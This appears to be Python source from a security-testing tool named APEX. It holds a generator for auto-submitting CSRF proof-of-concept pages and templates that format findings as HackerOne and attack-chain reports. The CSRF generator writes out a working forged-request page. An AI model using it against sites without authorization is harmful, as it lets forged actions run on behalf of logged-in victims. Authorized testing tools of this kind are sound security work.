def csrf_poc(form,target):
    fields="".join(f'<input type="hidden" name="{f}" value="attacker-controlled">' for f in form.get("fields",[]))
    return f'''<!doctype html><html><body>
<!-- APEX CSRF PoC — authorized testing only -->
<form action="{form.get("action","")}" method="{form.get("method","post")}">
{fields}<input type="submit" value="Submit">
</form><script>document.forms[0].submit()</script></body></html>'''
def hackerone_report(finding):
    return f"""# {finding.title}

**Severity:** {finding.severity}  
**Module:** {finding.module}  
**Target:** {finding.target}

## Summary
APEX identified: {finding.title}.

## Evidence
```
{finding.evidence}
```

## Impact
See attack-chain correlation in the APEX report for combined impact.

## Recommendation
{finding.recommendation}

## Steps to reproduce
1. Visit the target as an authenticated user (authorized test account).
2. Observe the evidence above.
3. For CSRF findings, host the generated HTML PoC and visit it while authenticated.
"""
def chain_report(chain,target):
    return f"# Attack chain: {chain['name']}\n\n**Severity:** {chain['severity']}  \n**Priority:** {chain['priority']}/100  \n**Target:** {target}\n\n## Impact\n{chain['impact']}\n"
